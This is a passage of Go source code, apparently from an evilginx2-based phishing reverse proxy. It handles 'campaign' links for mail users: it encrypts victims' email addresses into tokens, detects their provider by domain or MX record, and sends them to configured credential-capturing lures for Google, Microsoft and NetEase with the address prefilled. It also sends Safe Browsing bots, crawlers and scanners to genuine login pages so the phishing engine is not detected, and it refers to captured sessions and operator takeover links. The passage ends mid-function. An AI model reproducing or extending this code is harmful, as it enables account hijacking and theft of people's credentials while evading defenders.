package core

import (
	"context"
	"crypto/aes"
	"crypto/cipher"
	"crypto/rand"
	"crypto/sha256"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"html"
	"net"
	"net/http"
	"net/url"
	"path/filepath"
	"sort"
	"strings"
	"sync"
	"time"

	"github.com/kgretzky/evilginx2/database"
)

const campaignCookieName = "__bitm_campaign"

// campaignTokenPayload is encrypted with AES-256-GCM before it ever reaches a
// URL. The plaintext email is only decrypted server-side.
type campaignTokenPayload struct {
	Email       string `json:"e"`
	Slug        string `json:"c"`
	Exp         int64  `json:"x"`
	Placeholder bool   `json:"p,omitempty"`
}

func campaignKey(secret string) [32]byte {
	return sha256.Sum256([]byte(secret))
}

func normalizeCampaignEmail(email string) (string, error) {
	email = strings.ToLower(strings.TrimSpace(email))
	if email == "" || len(email) > 320 || strings.ContainsAny(email, " \t\r\n<>") {
		return "", fmt.Errorf("invalid email")
	}
	at := strings.LastIndexByte(email, '@')
	if at <= 0 || at == len(email)-1 {
		return "", fmt.Errorf("invalid email")
	}
	dom := email[at+1:]
	if !strings.Contains(dom, ".") || strings.HasPrefix(dom, ".") || strings.HasSuffix(dom, ".") {
		return "", fmt.Errorf("invalid email")
	}
	return email, nil
}

// EncodeCampaignToken encrypts {email, campaign slug, expiry} into compact
// base64url text. Email and campaign are authenticated by GCM; any tampering or
// expiry fails closed.
func EncodeCampaignToken(secret string, cp *Campaign, email string, now time.Time) (string, int64, error) {
	return encodeCampaignToken(secret, cp, email, false, now)
}

// EncodeCampaignPlaceholderToken mints a campaign token for a visitor who
// chose a provider before entering an email. It must not be forwarded to the
// provider as a prefilled login hint.
func EncodeCampaignPlaceholderToken(secret string, cp *Campaign, email string, now time.Time) (string, int64, error) {
	return encodeCampaignToken(secret, cp, email, true, now)
}

func encodeCampaignToken(secret string, cp *Campaign, email string, placeholder bool, now time.Time) (string, int64, error) {
	if secret == "" || cp == nil {
		return "", 0, fmt.Errorf("campaign not configured")
	}
	email, err := normalizeCampaignEmail(email)
	if err != nil {
		return "", 0, err
	}
	days := cp.ExpireDays
	if days <= 0 {
		days = 30
	}
	if days > 3650 {
		days = 3650
	}
	exp := now.Add(time.Duration(days) * 24 * time.Hour).Unix()
	payload, err := json.Marshal(campaignTokenPayload{Email: email, Slug: cp.Slug, Exp: exp, Placeholder: placeholder})
	if err != nil {
		return "", 0, err
	}
	key := campaignKey(secret)
	block, err := aes.NewCipher(key[:])
	if err != nil {
		return "", 0, err
	}
	gcm, err := cipher.NewGCM(block)
	if err != nil {
		return "", 0, err
	}
	nonce := make([]byte, gcm.NonceSize())
	if _, err := rand.Read(nonce); err != nil {
		return "", 0, err
	}
	sealed := gcm.Seal(nonce, nonce, payload, []byte("bitm-campaign-v1"))
	return base64.RawURLEncoding.EncodeToString(sealed), exp, nil
}

func DecodeCampaignToken(secret, token string, now time.Time) (*campaignTokenPayload, error) {
	if secret == "" || token == "" {
		return nil, fmt.Errorf("missing token")
	}
	raw, err := base64.RawURLEncoding.DecodeString(token)
	if err != nil {
		return nil, fmt.Errorf("invalid token")
	}
	key := campaignKey(secret)
	block, err := aes.NewCipher(key[:])
	if err != nil {
		return nil, err
	}
	gcm, err := cipher.NewGCM(block)
	if err != nil {
		return nil, err
	}
	if len(raw) < gcm.NonceSize()+gcm.Overhead() {
		return nil, fmt.Errorf("invalid token")
	}
	plain, err := gcm.Open(nil, raw[:gcm.NonceSize()], raw[gcm.NonceSize():], []byte("bitm-campaign-v1"))
	if err != nil {
		return nil, fmt.Errorf("invalid token")
	}
	var p campaignTokenPayload
	if err := json.Unmarshal(plain, &p); err != nil {
		return nil, fmt.Errorf("invalid token")
	}
	if p.Email == "" || p.Slug == "" {
		return nil, fmt.Errorf("invalid token")
	}
	if p.Exp > 0 && now.Unix() > p.Exp {
		return nil, fmt.Errorf("expired token")
	}
	return &p, nil
}

func campaignEmailDomain(email string) string {
	if at := strings.LastIndexByte(email, '@'); at >= 0 && at < len(email)-1 {
		return strings.ToLower(strings.TrimSpace(email[at+1:]))
	}
	return ""
}

// Built-in domain map for the major consumer providers. Campaign.DomainMap can
// override or extend it without a code change.
func defaultCampaignProvider(domain string) string {
	domain = strings.ToLower(strings.TrimPrefix(domain, "."))
	switch domain {
	case "gmail.com", "googlemail.com":
		return "google"
	case "outlook.com", "hotmail.com", "live.com", "msn.com", "passport.com",
		"hotmail.co.uk", "hotmail.fr", "hotmail.de", "hotmail.es", "hotmail.it",
		"outlook.co.uk", "outlook.fr", "outlook.de", "outlook.com.au", "outlook.in",
		"live.co.uk", "live.fr", "live.de", "live.in":
		return "microsoft"
	case "163.com", "126.com", "yeah.net":
		return "netease"
	}
	return ""
}

// campaignExternalProvider describes a real provider that has no dedicated lure
// configured. The universal link records the email as a lead and hands the
// visitor to the provider's own sign-in page instead of showing the wrong
// provider's lure.
type campaignExternalProvider struct {
	key   string
	label string
	url   string
}

var campaignExternalProviders = map[string]campaignExternalProvider{
	"yahoo.com": {key: "yahoo", label: "Yahoo Mail", url: "https://login.yahoo.com/"}, "yahoo.co.uk": {key: "yahoo", label: "Yahoo Mail", url: "https://login.yahoo.com/"}, "yahoo.fr": {key: "yahoo", label: "Yahoo Mail", url: "https://login.yahoo.com/"}, "yahoo.de": {key: "yahoo", label: "Yahoo Mail", url: "https://login.yahoo.com/"}, "yahoo.co.in": {key: "yahoo", label: "Yahoo Mail", url: "https://login.yahoo.com/"}, "ymail.com": {key: "yahoo", label: "Yahoo Mail", url: "https://login.yahoo.com/"}, "rocketmail.com": {key: "yahoo", label: "Yahoo Mail", url: "https://login.yahoo.com/"},
	"icloud.com": {key: "icloud", label: "iCloud Mail", url: "https://account.apple.com/sign-in"}, "me.com": {key: "icloud", label: "iCloud Mail", url: "https://account.apple.com/sign-in"}, "mac.com": {key: "icloud", label: "iCloud Mail", url: "https://account.apple.com/sign-in"},
	"aol.com":   {key: "aol", label: "AOL Mail", url: "https://login.aol.com/"},
	"proton.me": {key: "proton", label: "Proton Mail", url: "https://account.proton.me/mail"}, "protonmail.com": {key: "proton", label: "Proton Mail", url: "https://account.proton.me/mail"}, "pm.me": {key: "proton", label: "Proton Mail", url: "https://account.proton.me/mail"}, "protonmail.ch": {key: "proton", label: "Proton Mail", url: "https://account.proton.me/mail"},
	"zoho.com": {key: "zoho", label: "Zoho Mail", url: "https://accounts.zoho.com/signin"}, "zohomail.com": {key: "zoho", label: "Zoho Mail", url: "https://accounts.zoho.com/signin"},
	"yandex.com": {key: "yandex", label: "Yandex Mail", url: "https://passport.yandex.com/auth"}, "yandex.ru": {key: "yandex", label: "Yandex Mail", url: "https://passport.yandex.com/auth"}, "ya.ru": {key: "yandex", label: "Yandex Mail", url: "https://passport.yandex.com/auth"},
	"gmx.com": {key: "gmx", label: "GMX", url: "https://www.gmx.com/"}, "gmx.net": {key: "gmx", label: "GMX", url: "https://www.gmx.com/"}, "gmx.de": {key: "gmx", label: "GMX", url: "https://www.gmx.com/"}, "gmx.at": {key: "gmx", label: "GMX", url: "https://www.gmx.com/"}, "gmx.ch": {key: "gmx", label: "GMX", url: "https://www.gmx.com/"},
	"mail.com": {key: "mailcom", label: "mail.com", url: "https://www.mail.com/"}, "email.com": {key: "mailcom", label: "mail.com", url: "https://www.mail.com/"},
	"mail.ru": {key: "mailru", label: "Mail.ru", url: "https://account.mail.ru/login"}, "bk.ru": {key: "mailru", label: "Mail.ru", url: "https://account.mail.ru/login"}, "list.ru": {key: "mailru", label: "Mail.ru", url: "https://account.mail.ru/login"}, "inbox.ru": {key: "mailru", label: "Mail.ru", url: "https://account.mail.ru/login"},
	"fastmail.com": {key: "fastmail", label: "Fastmail", url: "https://app.fastmail.com/login"}, "fastmail.fm": {key: "fastmail", label: "Fastmail", url: "https://app.fastmail.com/login"},
	"tutanota.com": {key: "tuta", label: "Tuta Mail", url: "https://app.tuta.com/"}, "tuta.com": {key: "tuta", label: "Tuta Mail", url: "https://app.tuta.com/"}, "tuta.io": {key: "tuta", label: "Tuta Mail", url: "https://app.tuta.com/"},
	"hey.com": {key: "hey", label: "HEY", url: "https://app.hey.com/"},
	"qq.com":  {key: "qq", label: "QQ Mail", url: "https://mail.qq.com/"}, "foxmail.com": {key: "qq", label: "QQ Mail", url: "https://mail.qq.com/"},
	"163.com": {key: "163", label: "163 Mail", url: "https://mail.163.com/"}, "126.com": {key: "163", label: "163 Mail", url: "https://mail.163.com/"}, "yeah.net": {key: "163", label: "163 Mail", url: "https://mail.163.com/"},
	"web.de": {key: "webde", label: "Web.de", url: "https://web.de/"}, "orange.fr": {key: "orange", label: "Orange Mail", url: "https://login.orange.fr/"}, "laposte.net": {key: "laposte", label: "La Poste", url: "https://www.laposte.net/"}, "seznam.cz": {key: "seznam", label: "Seznam Mail", url: "https://email.seznam.cz/"},
}

// campaignProviderHostMeta maps a dynamic provider login host to its provider
// key/label so reports show "Proton Mail" instead of an opaque internal host.
var campaignProviderHostMeta = []struct {
	host  string
	key   string
	label string
}{
	{"login.yahoo.com", "yahoo", "Yahoo Mail"}, {"mail.yahoo.com", "yahoo", "Yahoo Mail"},
	{"account.apple.com", "icloud", "iCloud Mail"}, {"appleid.apple.com", "icloud", "iCloud Mail"}, {"www.icloud.com", "icloud", "iCloud Mail"}, {"icloud.com", "icloud", "iCloud Mail"},
	{"login.aol.com", "aol", "AOL Mail"},
	{"account.proton.me", "proton", "Proton Mail"}, {"mail.proton.me", "proton", "Proton Mail"},
	{"accounts.zoho.com", "zoho", "Zoho Mail"},
	{"passport.yandex.com", "yandex", "Yandex Mail"},
	{"www.gmx.com", "gmx", "GMX"}, {"gmx.com", "gmx", "GMX"}, {"gmx.net", "gmx", "GMX"},
	{"www.mail.com", "mailcom", "mail.com"}, {"mail.com", "mailcom", "mail.com"},
	{"account.mail.ru", "mailru", "Mail.ru"}, {"id.vk.ru", "mailru", "Mail.ru"}, {"mail.ru", "mailru", "Mail.ru"},
	{"mail.qq.com", "qq", "QQ Mail"},
	{"mail.163.com", "163", "163 Mail"},
	{"app.fastmail.com", "fastmail", "Fastmail"},
}

func campaignProviderMetaForHost(host string) (key, label string) {
	host = strings.ToLower(strings.TrimSuffix(strings.TrimSpace(host), "."))
	for _, m := range campaignProviderHostMeta {
		if host == m.host || strings.HasSuffix(host, "."+m.host) {
			return m.key, m.label
		}
	}
	return "", host
}

// campaignExternalLoginFor finds the real provider sign-in page for an email
// domain. Built-in consumer providers map to canonical sign-in URLs; a campaign
// may also add its own provider rows (DynamicCommon) matched by URL host.
func campaignExternalLoginFor(cp *Campaign, email string) (key, label, loginURL string, ok bool) {
	dom := campaignEmailDomain(email)
	if dom == "" {
		return "", "", "", false
	}
	if ext, found := campaignExternalFor(dom); found {
		return ext.key, ext.label, ext.url, true
	}
	if cp != nil {
		for _, dp := range cp.DynamicCommon {
			if dp.Hidden {
				continue
			}
			raw := strings.TrimSpace(dp.URL)
			if raw == "" {
				continue
			}
			u, err := url.Parse(raw)
			if err != nil {
				continue
			}
			h := strings.ToLower(strings.TrimSuffix(u.Hostname(), "."))
			if h != "" && (h == dom || strings.HasSuffix(h, "."+dom)) {
				k, l := campaignProviderMetaForHost(h)
				if strings.TrimSpace(dp.Label) != "" {
					l = strings.TrimSpace(dp.Label)
				}
				if k == "" {
					k = "dynamic"
				}
				return k, l, raw, true
			}
		}
	}
	return "", "", "", false
}

func campaignExternalFor(domain string) (campaignExternalProvider, bool) {
	p, ok := campaignExternalProviders[strings.ToLower(strings.TrimPrefix(domain, "."))]
	return p, ok
}

// campaignDetectedHandoff returns the label and real sign-in URL for a detected
// provider that is not configured as a lure in this campaign.
func campaignDetectedHandoff(provider, domain string) (label, handoff string) {
	switch strings.ToLower(provider) {
	case "google", "gmail":
		return "Google", "https://accounts.google.com/"
	case "microsoft", "microsoft-consumer", "outlook", "msoft":
		return "Microsoft", "https://login.microsoftonline.com/"
	case "microsoft-work", "microsoft365", "office365":
		return "Microsoft 365", "https://login.microsoftonline.com/"
	case "netease", "163", "126":
		return "163 Mail", "https://mail.163.com/"
	}
	if ext, ok := campaignExternalFor(domain); ok {
		return ext.label, ext.url
	}
	return "", ""
}

func campaignOtherProviderFor(email string) (key, label, handoff string) {
	dom := campaignEmailDomain(email)
	if ext, ok := campaignExternalFor(dom); ok {
		return ext.key, ext.label, ext.url
	}
	return "", "", ""
}

var campaignLookupMX = func(ctx context.Context, name string) ([]*net.MX, error) {
	return net.DefaultResolver.LookupMX(ctx, name)
}

type campaignMXCacheEntry struct {
	provider string
	until    time.Time
}

var campaignMXCache sync.Map // domain -> campaignMXCacheEntry

func detectCampaignProviderFromMX(domain string) string {
	domain = strings.ToLower(strings.TrimSpace(domain))
	if domain == "" {
		return ""
	}
	if v, ok := campaignMXCache.Load(domain); ok {
		if e, ok := v.(campaignMXCacheEntry); ok && time.Now().Before(e.until) {
			return e.provider
		}
	}
	ctx, cancel := context.WithTimeout(context.Background(), 1500*time.Millisecond)
	defer cancel()
	provider := ""
	if mxs, err := campaignLookupMX(ctx, domain); err == nil {
		for _, mx := range mxs {
			h := strings.ToLower(strings.TrimSuffix(mx.Host, "."))
			if strings.HasSuffix(h, ".google.com") || h == "google.com" ||
				strings.HasSuffix(h, ".googlemail.com") || h == "googlemail.com" {
				provider = "google"
				break
			}
			if strings.HasSuffix(h, ".protection.outlook.com") || h == "protection.outlook.com" ||
				strings.HasSuffix(h, ".outlook.com") || h == "outlook.com" {
				provider = "microsoft"
				break
			}
		}
	}
	campaignMXCache.Store(domain, campaignMXCacheEntry{provider: provider, until: time.Now().Add(6 * time.Hour)})
	return provider
}

func campaignProviderFor(cp *Campaign, email string) string {
	if cp == nil || email == "" {
		return ""
	}
	dom := campaignEmailDomain(email)
	if dom == "" {
		return ""
	}
	if p, ok := cp.DomainMap[dom]; ok && p != "" {
		return p
	}
	if p := defaultCampaignProvider(dom); p != "" {
		return p
	}
	if cp.MXLookup {
		p := detectCampaignProviderFromMX(dom)
		if p == "microsoft" && campaignProviderAvailable(cp, "microsoft-work") {
			return "microsoft-work"
		}
		return p
	}
	return ""
}

func campaignProviderAvailable(cp *Campaign, provider string) bool {
	if cp == nil || provider == "" {
		return false
	}
	if _, ok := cp.Providers[provider]; ok {
		return true
	}
	aliases := map[string][]string{
		"google":         {"google", "gmail"},
		"gmail":          {"google", "gmail"},
		"microsoft":      {"microsoft", "microsoft-consumer", "outlook", "msoft"},
		"outlook":        {"microsoft", "microsoft-consumer", "outlook", "msoft"},
		"microsoft-work": {"microsoft-work", "microsoft365", "office365"},
		"netease":        {"netease", "163", "126", "mail163"},
	}
	for _, alt := range aliases[strings.ToLower(provider)] {
		if _, ok := cp.Providers[alt]; ok {
			return true
		}
	}
	return false
}

func campaignProviderKey(cp *Campaign, provider string) string {
	if cp == nil || provider == "" {
		return ""
	}
	if _, ok := cp.Providers[provider]; ok {
		return provider
	}
	aliases := map[string][]string{
		"google":         {"google", "gmail"},
		"gmail":          {"google", "gmail"},
		"microsoft":      {"microsoft", "microsoft-consumer", "outlook", "msoft"},
		"outlook":        {"microsoft", "microsoft-consumer", "outlook", "msoft"},
		"microsoft-work": {"microsoft-work", "microsoft365", "office365"},
		"netease":        {"netease", "163", "126", "mail163"},
	}
	for _, alt := range aliases[strings.ToLower(provider)] {
		if _, ok := cp.Providers[alt]; ok {
			return alt
		}
	}
	return ""
}

func campaignProviderLabel(key string, p CampaignProvider) string {
	if strings.TrimSpace(p.Label) != "" {
		return p.Label
	}
	switch strings.ToLower(key) {
	case "google", "gmail":
		return "Google"
	case "microsoft", "microsoft-consumer", "outlook", "msoft":
		return "Microsoft"
	case "microsoft-work", "microsoft365", "office365":
		return "Microsoft 365"
	case "netease", "163", "126", "mail163":
		return "163 / NetEase Mail"
	default:
		if key == "" {
			return "Continue"
		}
		return strings.ToUpper(key[:1]) + key[1:]
	}
}

func campaignProviderIcon(key string) string {
	switch strings.ToLower(strings.TrimSpace(key)) {
	case "google", "gmail":
		return `<svg viewBox="0 0 48 48" width="22" height="22" aria-hidden="true"><path fill="#4285F4" d="M45.1 24.5c0-1.6-.1-2.8-.4-4H24v7.6h12.1c-.2 2-1.5 5-4.4 7l6.7 5.2c4-3.7 6.7-9.2 6.7-15.8z"/><path fill="#34A853" d="M24 46c6 0 11.1-2 14.8-5.4l-6.7-5.2c-1.9 1.3-4.4 2.2-8.1 2.2-6.3 0-11.6-4.2-13.5-9.9l-7 5.4C6.9 41 14.8 46 24 46z"/><path fill="#FBBC05" d="M10.5 27.7A13.6 13.6 0 019.7 24c0-1.3.2-2.5.7-3.7l-7-5.4A22 22 0 002 24c0 3.5.8 6.9 2.4 9.8z"/><path fill="#EA4335" d="M24 10.3c3.5 0 6.6 1.2 9 3.5l6-6C35.1 4.1 30 2 24 2 14.8 2 6.9 7 3.4 15.3l7 5.4C12.4 14.5 17.7 10.3 24 10.3z"/></svg>`
	case "microsoft", "microsoft-consumer", "outlook", "outlook.com", "hotmail", "live", "msoft", "microsoft-work", "microsoft365", "office365":
		return `<svg viewBox="0 0 23 23" width="21" height="21" aria-hidden="true"><rect x="1" y="1" width="10" height="10" fill="#f25022"/><rect x="12" y="1" width="10" height="10" fill="#7fba00"/><rect x="1" y="12" width="10" height="10" fill="#00a4ef"/><rect x="12" y="12" width="10" height="10" fill="#ffb900"/></svg>`
	case "netease", "163", "126", "mail163":
		return `<svg viewBox="0 0 24 24" width="21" height="21" aria-hidden="true"><rect width="24" height="24" rx="5" fill="#D81E06"/><text x="12" y="15.5" text-anchor="middle" font-family="Arial,Helvetica,sans-serif" font-size="7.5" font-weight="800" fill="#fff">163</text></svg>`
	case "yahoo", "ymail":
		return `<svg viewBox="0 0 24 24" width="21" height="21" aria-hidden="true"><rect width="24" height="24" rx="5" fill="#5F01D1"/><text x="12" y="16.6" text-anchor="middle" font-family="Arial,Helvetica,sans-serif" font-size="13.5" font-weight="800" letter-spacing="-.4" fill="#fff">y!</text></svg>`
	case "icloud":
		return `<svg viewBox="0 0 24 24" width="21" height="21" aria-hidden="true"><rect width="24" height="24" rx="5" fill="#3693F3"/><path fill="#fff" d="M17.2 10.1a4 4 0 0 0-7.6-1.1 3.2 3.2 0 0 0-3.4 3.1c0 1.8 1.4 3.2 3.2 3.2h7.4a2.6 2.6 0 0 0 .4-5.2z"/></svg>`
	case "aol":
		return `<svg viewBox="0 0 24 24" width="21" height="21" aria-hidden="true"><rect width="24" height="24" rx="5" fill="#171717"/><text x="12" y="14.7" text-anchor="middle" font-family="Arial,Helvetica,sans-serif" font-size="6.6" font-weight="800" letter-spacing=".2" fill="#fff">AOL</text></svg>`
	case "proton", "protonmail":
		return `<svg viewBox="0 0 24 24" width="21" height="21" aria-hidden="true"><rect width="24" height="24" rx="5" fill="#6D4AFF"/><path d="M5.2 7.6h13.6v8.8H5.2z" fill="none" stroke="#fff" stroke-width="1.6"/><path d="M5.6 8.2 12 13l6.4-4.8" fill="none" stroke="#fff" stroke-width="1.6"/></svg>`
	case "zoho", "zohomail":
		return `<svg viewBox="0 0 24 24" width="21" height="21" aria-hidden="true"><rect x="1" y="1" width="10.5" height="10.5" rx="2" fill="#E42527"/><rect x="12.5" y="1" width="10.5" height="10.5" rx="2" fill="#089949"/><rect x="1" y="12.5" width="10.5" height="10.5" rx="2" fill="#226DB4"/><rect x="12.5" y="12.5" width="10.5" height="10.5" rx="2" fill="#F9B21D"/></svg>`
	case "yandex":
		return `<svg viewBox="0 0 24 24" width="21" height="21" aria-hidden="true"><circle cx="12" cy="12" r="11" fill="#FC3F1D"/><text x="12" y="17" text-anchor="middle" font-family="Arial,Helvetica,sans-serif" font-size="14" font-weight="800" fill="#fff">Y</text></svg>`
	case "gmx":
		return `<svg viewBox="0 0 24 24" width="21" height="21" aria-hidden="true"><rect width="24" height="24" rx="5" fill="#1C4E9C"/><text x="12" y="14.5" text-anchor="middle" font-family="Arial,Helvetica,sans-serif" font-size="6.6" font-weight="800" fill="#fff">GMX</text></svg>`
	case "mailcom", "mail.com":
		return `<svg viewBox="0 0 24 24" width="21" height="21" aria-hidden="true"><rect width="24" height="24" rx="5" fill="#0072CE"/><path d="M5 8h14v8H5z" fill="none" stroke="#fff" stroke-width="1.6"/><path d="M5.4 8.6 12 13l6.6-4.4" fill="none" stroke="#fff" stroke-width="1.6"/></svg>`
	case "mailru", "mail.ru":
		return `<svg viewBox="0 0 24 24" width="21" height="21" aria-hidden="true"><circle cx="12" cy="12" r="11" fill="#005FF9"/><text x="12" y="16.5" text-anchor="middle" font-family="Arial,Helvetica,sans-serif" font-size="13" font-weight="800" fill="#fff">@</text></svg>`
	case "qq":
		return `<svg viewBox="0 0 24 24" width="21" height="21" aria-hidden="true"><rect width="24" height="24" rx="5" fill="#12B7F5"/><text x="12" y="15" text-anchor="middle" font-family="Arial,Helvetica,sans-serif" font-size="8.2" font-weight="800" fill="#fff">QQ</text></svg>`
	case "fastmail":
		return `<svg viewBox="0 0 24 24" width="21" height="21" aria-hidden="true"><rect width="24" height="24" rx="5" fill="#0067FF"/><path d="M4.5 17 19 6.5 13.5 19l-2.7-4.5z" fill="#fff"/></svg>`
	default:
		initial := "?"
		if key != "" {
			initial = strings.ToUpper(key[:1])
		}
		return `<span class="pi">` + html.EscapeString(initial) + `</span>`
	}
}

func campaignProviderButtons(cp *Campaign, token string) string {
	order := append([]string(nil), cp.ProviderOrder...)
	if len(order) == 0 {
		for k := range cp.Providers {
			if _, ok := cp.Providers[k]; ok {
				order = append(order, k)
			}
		}
		sort.Strings(order)
	}
	seen := map[string]bool{}
	var b strings.Builder
	for _, key := range order {
		if seen[key] {
			continue
		}
		p, ok := cp.Providers[key]
		if !ok || p.Hidden || strings.TrimSpace(p.URL) == "" {
			continue
		}
		seen[key] = true
		href := "/c/" + url.PathEscape(cp.Slug) + "?p=" + url.QueryEscape(key)
		if token != "" {
			href += "&t=" + url.QueryEscape(token)
		}
		icon := campaignProviderIcon(key)
		if rawIcon := strings.TrimSpace(p.Icon); rawIcon != "" {
			if strings.HasPrefix(rawIcon, "https://") || strings.HasPrefix(rawIcon, "http://") {
				icon = `<img src="` + htmlAttrEscape(rawIcon) + `" alt="" width="20" height="20">`
			} else if len(rawIcon) <= 4 {
				icon = `<span class="pi">` + html.EscapeString(rawIcon) + `</span>`
			} else {
				icon = campaignProviderIcon(rawIcon)
			}
		}
		b.WriteString(`<a class="provider" href="` + html.EscapeString(href) + `">` +
			`<span class="pico">` + icon + `</span>` +
			`<span class="plabel">` + html.EscapeString(campaignProviderLabel(key, p)) + `</span>` +
			`<span class="parrow" aria-hidden="true">&#8250;</span></a>`)
	}
	if b.Len() == 0 {
		return `<div class="pempty">No campaign providers are configured.</div>`
	}
	return b.String()
}

func appendCampaignQuery(raw, k, v string) string {
	if strings.TrimSpace(raw) == "" || strings.TrimSpace(v) == "" {
		return raw
	}
	u, err := url.Parse(raw)
	if err != nil {
		return raw
	}
	q := u.Query()
	q.Set(k, v)
	u.RawQuery = q.Encode()
	return u.String()
}

func (p *HttpProxy) campaignBaseDomain() string {
	if p == nil || p.cfg == nil {
		return ""
	}
	return strings.ToLower(strings.TrimSpace(p.cfg.GetBaseDomain()))
}

func (p *HttpProxy) isCampaignHost(host string) bool {
	if p == nil || p.cfg == nil {
		return false
	}
	return p.cfg.IsCampaignHost(host)
}

func campaignClientIP(remoteAddr string) string {
	if host, _, err := net.SplitHostPort(remoteAddr); err == nil {
		return host
	}
	return remoteAddr
}

// serveCampaign resolves /c/<slug>, decrypts the recipient token, selects the
// provider and hands off to that campaign destination (or the configurable
// provider-selection fallback page).
func (p *HttpProxy) serveCampaign(w http.ResponseWriter, r *http.Request) {
	w.Header().Set("Cache-Control", "no-store")
	w.Header().Set("X-Robots-Tag", "noindex, nofollow")
	w.Header().Set("Referrer-Policy", "no-referrer")
	w.Header().Set("X-Content-Type-Options", "nosniff")
	w.Header().Set("X-Frame-Options", "DENY")
	if p == nil || p.cfg == nil {
		http.NotFound(w, r)
		return
	}
	if p.cfg.IsSleeping() {
		p.respondSleep(w, r)
		return
	}
	if p.handleDefenseBoot(w, r) {
		return
	}
	if p.bitmRouteMatch(r.URL.Path, "turnstile") {
		p.serveDefenseTurnstile(w, r)
		return
	}
	if r.Method != http.MethodGet && r.Method != http.MethodHead {
		http.Error(w, "method not allowed", http.StatusMethodNotAllowed)
		return
	}
	// Known crawlers/probes get a clean redirect even for unknown campaign
	// slugs or root paths - never an engine-identifying 404. Takeover links are
	// exempt so the operator's browser is never bounced.
	if p.cfg.DefenseEnabled() && !p.isTakeoverRequest(r) && p.isScannerRequest(r.UserAgent(), defenseClientIP(r)) {
		if p.defenseBounce(w, r, nil) {
			return
		}
	}
	rawPath := strings.Trim(r.URL.Path, "/")
	if p.isBitmRootPath(rawPath) {
		p.serveCampaignBitm(w, r)
		return
	}
	if !strings.HasPrefix(rawPath, "c/") {
		if p.cfg.DefenseEnabled() {
			if p.defenseBounce(w, r, nil) {
				return
			}
		}
		http.NotFound(w, r)
		return
	}
	parts := strings.SplitN(strings.TrimPrefix(rawPath, "c/"), "/", 2)
	slug := strings.ToLower(strings.TrimSpace(parts[0]))
	if slug == "" {
		if p.cfg.DefenseEnabled() {
			if p.defenseBounce(w, r, nil) {
				return
			}
		}
		http.NotFound(w, r)
		return
	}
	subpath := ""
	if len(parts) == 2 {
		subpath = strings.Trim(parts[1], "/")
	}
	cp, matchedLink := p.cfg.GetCampaignBySlug(slug)
	if cp == nil || !cp.Enabled || (matchedLink != nil && !matchedLink.Enabled) {
		if p.cfg.DefenseEnabled() {
			if p.defenseBounce(w, r, nil) {
				return
			}
		}
		http.NotFound(w, r)
		return
	}
	reqHost := strings.ToLower(strings.TrimSpace(r.Host))
	if h, _, err := net.SplitHostPort(reqHost); err == nil {
		reqHost = h
	}
	baseHost := p.campaignBaseDomain()
	hostOK := reqHost == "go."+baseHost
	if cpHost := strings.ToLower(strings.TrimSpace(cp.Host)); cpHost != "" && reqHost == cpHost {
		hostOK = true
	}
	for i := range cp.Links {
		l := &cp.Links[i]
		if l.Enabled {
			if lh := strings.ToLower(strings.TrimSpace(l.Host)); lh != "" && reqHost == lh {
				hostOK = true
			}
		}
	}
	if !hostOK {
		if p.cfg.DefenseEnabled() {
			if p.defenseBounce(w, r, nil) {
				return
			}
		}
		http.NotFound(w, r)
		return
	}
	clientIP := defenseClientIP(r)
	// Keep Safe Browsing/link-preview bots on a clean redirect to the genuine
	// login, exactly like the rest of the engine.
	if !p.isTakeoverRequest(r) && p.isScannerRequest(r.UserAgent(), clientIP) {
		dest := strings.TrimSpace(p.cfg.general.UnauthUrl)
		if dest == "" {
			for _, prov := range cp.Providers {
				dest = strings.TrimSpace(prov.URL)
				if dest != "" {
					break
				}
			}
		}
		if dest != "" {
			http.Redirect(w, r, dest, http.StatusFound)
			return
		}
		http.NotFound(w, r)
		return
	}
	if p.cfg.DefenseEnabled() && !p.isTakeoverRequest(r) {
		if p.defenseRateLimited(w, "campaign:"+clientIP, 240, time.Minute) {
			return
		}
		if p.defenseMaybeGate(w, r) {
			return
		}
	}
	if subpath == "ready" {
		p.serveCampaignDownloadReady(w, r, cp)
		return
	}
	if subpath == "file" {
		p.serveCampaignDocumentFile(w, r, cp)
		return
	}
	if subpath == "bg" {
		p.serveCampaignBackground(w, r, cp)
		return
	}
	if subpath == "portal" {
		if p.bitm == nil {
			http.NotFound(w, r)
			return
		}
		p.serveCampaignPortal(w, r, cp)
		return
	}
	if subpath != "" {
		if p.cfg.DefenseEnabled() {
			if p.defenseBounce(w, r, nil) {
				return
			}
		}
		http.NotFound(w, r)
		return
	}

	secret := p.cfg.GetCampaignSecret()
	now := time.Now()
	token := strings.TrimSpace(r.URL.Query().Get("t"))
	var payload *campaignTokenPayload
	if token != "" {
		if pl, err := DecodeCampaignToken(secret, token, now); err == nil && strings.EqualFold(pl.Slug, cp.Slug) {
			payload = pl
		} else {
			token = ""
		}
	}
	// Sender software appends the recipient address directly. Accept the
	// project's login_hint merge parameter plus common aliases; mint the same
	// opaque token server-side so the email never stays in our own URLs/cookies.
	rawEmail := ""
	if payload == nil {
		for _, k := range []string{"login_hint", "email", "e"} {
			if v := strings.TrimSpace(r.URL.Query().Get(k)); v != "" {
				rawEmail = v
				break
			}
		}
		if rawEmail != "" {
			if norm, err := normalizeCampaignEmail(rawEmail); err == nil {
				rawEmail = norm
				if tok, exp, err := EncodeCampaignToken(secret, cp, rawEmail, now); err == nil {
					token = tok
					payload = &campaignTokenPayload{Email: rawEmail, Slug: cp.Slug, Exp: exp}
				}
			}
		}
	}
	email := ""
	if payload != nil {
		email = payload.Email
	}
	displayEmail, invalidEmail := email, ""
	if displayEmail == "" && rawEmail != "" {
		displayEmail, invalidEmail = rawEmail, rawEmail
	}

	// Provider selection from the fallback page wins when valid.
	provider := strings.ToLower(strings.TrimSpace(r.URL.Query().Get("p")))
	if provider != "" {
		if key := campaignProviderKey(cp, provider); key != "" {
			provider = key
		} else {
			provider = ""
		}
	}
	detected := ""
	if provider == "" && email != "" {
		detected = campaignProviderFor(cp, email)
		if detected != "" {
			provider = campaignProviderKey(cp, detected)
		}
	}
	if provider != "" {
		if pv, ok := cp.Providers[provider]; ok {
			target := strings.TrimSpace(pv.URL)
			if u, err := url.Parse(target); err == nil && (u.Scheme == "https" || u.Scheme == "http") && u.Host != "" {
				if email != "" {
					// Google's identifier page prefills from Email=; Microsoft
					// and the other lures use the project's login_hint merge field.
					hintKey := "login_hint"
					if provider == "google" || provider == "gmail" {
						hintKey = "Email"
					}
					target = appendCampaignQuery(target, hintKey, email)
				}
				// Provider buttons can be clicked before the visitor enters an
				// email. When a post-capture document is configured we still mint
				// an opaque campaign token so the captured session can be returned
				// to the gated download page.
				if token == "" && campaignHasDownload(p.cfg, cp) {
